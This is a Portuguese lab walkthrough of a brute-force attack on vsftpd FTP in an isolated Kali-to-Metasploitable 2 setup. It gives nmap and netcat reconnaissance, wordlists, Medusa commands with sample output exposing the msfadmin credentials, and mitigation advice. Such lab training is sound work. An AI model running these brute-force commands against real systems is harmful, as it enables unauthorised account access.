# Cenário 1 — Ataque de Força Bruta em FTP

## Visão Geral

| Item | Detalhe |
|---|---|
| **Objetivo** | Descobrir credenciais válidas do serviço FTP via força bruta |
| **Ferramenta** | Medusa |
| **Serviço Alvo** | vsftpd 2.3.4 (porta 21) |
| **VM Atacante** | Kali Linux — 192.168.56.101 |
| **VM Alvo** | Metasploitable 2 — 192.168.56.102 |

---

## Etapa 1 — Reconhecimento

Antes de atacar, confirmar que o serviço FTP está ativo e identificar sua versão:

```bash
# Scan direcionado à porta 21
nmap -sV -p 21 192.168.56.102
```

**Saída esperada:**
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

Também podemos tentar uma conexão manual para observar o banner:

```bash
# Conexão manual ao FTP para ver o banner
nc 192.168.56.102 21
```

**Saída:**
```
220 (vsFTPd 2.3.4)
```

> 💡 **Nota:** O banner revela a versão exata do serviço. Isso já é uma informação valiosa para um atacante e uma vulnerabilidade de information disclosure.

---

## Etapa 2 — Preparar as Wordlists

### Wordlist de Usuários (`wordlists/usuarios.txt`)

```
admin
msfadmin
user
root
guest
ftp
test
postgres
service
nobody
```

### Wordlist de Senhas (`wordlists/senhas.txt`)

```
password
123456
admin
msfadmin
root
toor
letmein
qwerty
abc123
password123
guest
test
changeme
welcome
master
1234
12345
123456789
iloveyou
shadow
```

> Em um cenário real, atacantes usam wordlists massivas como `rockyou.txt` (14+ milhões de senhas). No Kali, ela está disponível em `/usr/share/wordlists/rockyou.txt.gz`.

---

## Etapa 3 — Executar o Ataque com Medusa

```bash
# Ataque de força bruta FTP com Medusa
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f -v 4
```

### Explicação dos Parâmetros

| Parâmetro | Descrição |
|---|---|
| `-h 192.168.56.102` | Endereço IP do host alvo |
| `-U wordlists/usuarios.txt` | Arquivo com lista de nomes de usuário |
| `-P wordlists/senhas.txt` | Arquivo com lista de senhas |
| `-M ftp` | Módulo do protocolo FTP |
| `-t 4` | 4 threads paralelas (tentativas simultâneas) |
| `-f` | Parar após encontrar a primeira credencial válida |
| `-v 4` | Verbosidade máxima (exibir cada tentativa) |

### Saída Esperada (parcial)

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks

GENERAL: Timing - 4 of 200 threads, 0 hosts, 0 of 0 total logins

ATTEMPT: [ftp] Host: 192.168.56.102 (1/1) User: admin (1/10) Password: password (1/20)
ATTEMPT: [ftp] Host: 192.168.56.102 (1/1) User: admin (1/10) Password: 123456 (2/20)
ATTEMPT: [ftp] Host: 192.168.56.102 (1/1) User: admin (1/10) Password: admin (3/20)
...
ATTEMPT: [ftp] Host: 192.168.56.102 (1/1) User: msfadmin (2/10) Password: msfadmin (4/20)

ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]

GENERAL: Medusa has finished (1 of 1 hosts completed).
```

---

## Etapa 4 — Validar o Acesso

Após encontrar as credenciais, validar manualmente:

```bash
# Conectar via FTP com as credenciais encontradas
ftp 192.168.56.102
```

```
Connected to 192.168.56.102.
220 (vsFTPd 2.3.4)
Name (192.168.56.102:kali): msfadmin
331 Please specify the password.
Password: msfadmin
230 Login successful.
ftp> ls
ftp> pwd
ftp> quit
```

**Acesso confirmado com sucesso!**

---

## Etapa 5 — Variações do Ataque

### 5.1 Ataque com usuário fixo (apenas variando senhas)

```bash
# Testar apenas o usuário "msfadmin" contra a wordlist de senhas
medusa -h 192.168.56.102 -u msfadmin -P wordlists/senhas.txt -M ftp -t 4 -f -v 4
```

### 5.2 Ataque usando a wordlist rockyou

```bash
# Descompactar a rockyou (caso necessário)
sudo gunzip /usr/share/wordlists/rockyou.txt.gz

# Usar rockyou (CUIDADO: 14 milhões de senhas, demora muito!)
medusa -h 192.168.56.102 -u msfadmin -P /usr/share/wordlists/rockyou.txt -M ftp -t 8 -f -v 2
```

### 5.3 Monitorar as tentativas no alvo

No Metasploitable 2, monitorar os logs:

```bash
# Ver tentativas de login no log do vsftpd
tail -f /var/log/vsftpd.log
```

---

## Análise e Mitigação

### Por que o ataque funcionou?

1. **Senha fraca:** `msfadmin` como senha é extremamente fraca e previsível
2. **Sem rate limiting:** O vsftpd não limita tentativas de login
3. **Sem lockout:** A conta não é bloqueada após falhas sucessivas
4. **FTP sem criptografia:** Credenciais trafegam em texto plano

### Como mitigar?

| Medida | Implementação |
|---|---|
| **Fail2Ban** | Bloquear IP após 3 tentativas falhas |
| **Senha forte** | Mínimo 12 caracteres com complexidade |
| **Desativar FTP** | Usar SFTP/SCP em vez de FTP |
| **Firewall** | Restringir acesso à porta 21 por IP |
| **Monitoramento** | Alertar sobre tentativas de brute force |

---